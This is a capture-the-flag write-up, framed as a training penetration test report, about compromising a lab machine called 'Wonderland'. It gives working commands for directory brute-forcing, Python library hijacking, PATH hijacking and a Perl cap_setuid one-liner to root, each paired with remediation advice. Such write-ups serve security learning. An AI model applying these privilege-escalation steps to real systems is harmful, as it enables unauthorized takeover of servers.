# Security Audit Report - "Wonderland" Machine

Author's Note: This write-up is intended as a personal training exercise to practice delivering a complete, professional, and well-organized report of my penetration testing activities.

## 1. Executive Summary

This report outlines the steps taken to fully compromise the "Wonderland" server. The intrusion began by discovering a password left in plain text within the source code of a hidden webpage. Once inside the server, I was able to pivot between users by exploiting configuration errors in scripts (using Library Hijacking and PATH variable manipulation techniques). Finally, improper management of permissions (Capabilities) on the Perl binary allowed me to obtain administrative rights (Root).


## 2. Vulnerability Details
### VULNERABILITY 1: Hardcoded Credentials in Source Code (Initial Access)

* **Risk Level:** Critical

* **Type:** Information Disclosure

**Description**:
The web server left a password written in plain text directly in the HTML source code of a hidden page. This bad practice allows anyone to gain unauthorized access to the server.

**How to Reproduce (Proof of Concept):**

1. **Basic Scanning**

I started with a classic Nmap scan to identify the open ports on the machine:

```bash
nmap -sS <TARGET_IP>
```

*Result:* I found two open ports: port 22 (SSH) and port 80 (Web Server).

2. **Web Enumeration**

Looking at the source code of the homepage, I noticed an /img/ directory. To search for other hidden folders, I launched a dictionary attack using the dirb tool:

```bash
dirb http://<TARGET_IP> /usr/share/wordlists/dirb/common.txt
```

The tool found an /r/ directory, which contained an /a/ directory. Given the theme of the machine (Alice in Wonderland), I guessed the rest of the path: /r/a/b/b/i/t/.

3. **Password Discovery**

When browsing to the page `http://<TARGET_IP>/r/a/b/b/i/t/`, nothing special appeared on the screen. However, by inspecting the HTML source code of the page, I found a hidden paragraph (with the CSS property `display: none;`) containing the credentials for the user alice.

4. **Server Connection**

I used this password to log in legitimately to the server via SSH, obtaining my initial access:

```bash
ssh alice@<TARGET_IP>
```

**Risk to the Company (Impact):**

An external attacker, simply by browsing the website, can find this password and log directly into the server. This bypasses the entire perimeter security.

**Remediation:**

* Never write passwords or sensitive information in hardcoded format within a webpage's HTML code.

* Disable directory listing and indexing on the web server.

* For the SSH service, it is best to block password authentication and enforce the use of cryptographic keys.

### VULNERABILITY 2: Python Library Hijacking (Pivoting to user rabbit)

* **Risk Level:** High

* **Type:** Local Privilege Escalation

**Description:**
The user `alice` has the right to execute a specific Python script with the privileges of the user rabbit via the `sudo` command. The script calls a standard library (like `random`). By creating a fake file with the same name in the current directory, Python will load my malicious file instead of the real one, allowing me to execute code as rabbit.

**How to Reproduce (Proof of Concept):**

1. **Privilege Analysis and Discovery**

While looking for the "flag" file (using `find` and `locate` commands), I noticed that the root.txt file was curiously located in Alice's directory, but I did not have permissions to read it. I also noticed a Python script.
I typed the following command to check my special privileges:

```bash
sudo -l
```

*Result:* The system indicated that I could run the Python script as the user rabbit without a password.

2. **Creating the Fake Module**

The Python script uses the `random` library. Since Python searches for libraries in the directory where the script is located before looking in system folders, I created a file named `random.py` in Alice's folder:

```python
import os
os.system("/bin/bash")
```

3. **Exploitation**

I launched the script with `rabbit` privileges as authorized by `sudo -l`:
```bash
sudo -u rabbit python3 walrus_and_the_carpenter.py
```
The script loaded my fake `random.py` file, which opened a terminal (shell) with the identity of the user `rabbit`.

### VULNERABILITY 3: PATH Variable Manipulation (Pivoting to user hatter)

* **Risk Level:** High

* **Type:** Local Privilege Escalation / PATH Hijacking

**Description:**
In the directory of the user `rabbit`, a program named `teaParty` runs with the privileges of the user `hatter`. This program calls the system command `date` without specifying its absolute path like `/bin/date`. It is therefore possible to modify the `PATH` environment variable to force the program to execute a fake `date` file created by the attacker.

**How to Reproduce (Proof of Concept):**

1. **Binary Analysis**
By going to rabbit's directory, I found the file `teaParty`. Analyzing it, I realized it called the `date` command.

2. **Creating the Fake Command and Modifying the PATH**
I moved to the `/tmp` directory (where I have write permissions) and created a file named `date` containing a script to open a terminal:
```bash
echo "/bin/bash" > date
chmod +x date
```
Then, I temporarily modified my `PATH` environment variable so that the system would look for commands in `/tmp` first:
```bash 
export PATH=/tmp:$PATH
```
3. **Exploitation and Persistence**

I ran the `teaParty` program again. Instead of displaying the date, it executed my script in `/tmp` and gave me access as `hatter`.
To get a cleaner and more stable access, I read the `password.txt` file present in hatter's directory. I was then able to log in directly from my machine via SSH with his account and password.

**Remediation (VULN 2 & VULN 3):**

* In Python scripts, ensure that users cannot write in the execution directory, or specify absolute paths for libraries.

* In system programs (like teaParty), always use the absolute path of commands (e.g., /bin/date instead of just date). This prevents PATH manipulation.

* Never store passwords in plain text in text files (password.txt).

### VULNERABILITY 4: Excessive Special Permissions (Capabilities) on Perl

* **Risk Level:** Critical

* **Type:** Full Privilege Escalation (Root)

**Description:**
The system uses the Linux `Capabilities` mechanism, which allows assigning specific privileges to a program without giving it full Root rights. Here, the `perl` binary possesses the capability `cap_setuid+ep`. This means that any user running Perl can force the program to change its identity (UID) to become `root`.

**How to Reproduce (Proof of Concept):**

1. **Enumeration and Vulnerability Research**

Once connected as `hatter`, I looked for a way to become `root`.

> *Audit Note: Automated analysis (via `LinPEAS`) and manual analysis revealed that the target's Linux `kernel` was old and potentially vulnerable to several privilege escalation flaws (including `CVE-2021-22555`). I attempted to compile and launch a C exploit for this flaw. However, the exploit proved unstable on this target and failed to grant access. To avoid crashing the machine, I pivoted to another method.*

I searched for dangerous local application configurations with the command:

```bash
getcap -r / 2>/dev/null
```

*Result:* I discovered that the Perl program had unusual rights:

```bash
/usr/bin/perl = cap_setuid+ep
```

2. **Exploitation**

Leveraging reference sites like `GTFOBins`, I used this Perl capability to ask it to change my identity to user 0 (the Root identifier) and open a terminal:

```bash
perl -e 'use POSIX qw(setuid); POSIX::setuid(0); exec "/bin/bash";'
```

3. **Capturing the Flags**

Thanks to this command, I instantly became the root user. I was able to read the `/root/user.txt` and the `/home/alice/root.txt` file, validating the total compromise of the machine.

**Impact (Risk to the Company):**

Any user with even very limited access on the machine can execute this single line of command to become the super user of the server, thus being able to steal, modify, or destroy all data.

**Remediation:**

* Remove the `cap_setuid+ep` capability from the Perl binary with the command: `sudo setcap -r /usr/bin/perl`.

* If Perl truly needs specific rights, restrict its execution to a specific restricted group of users.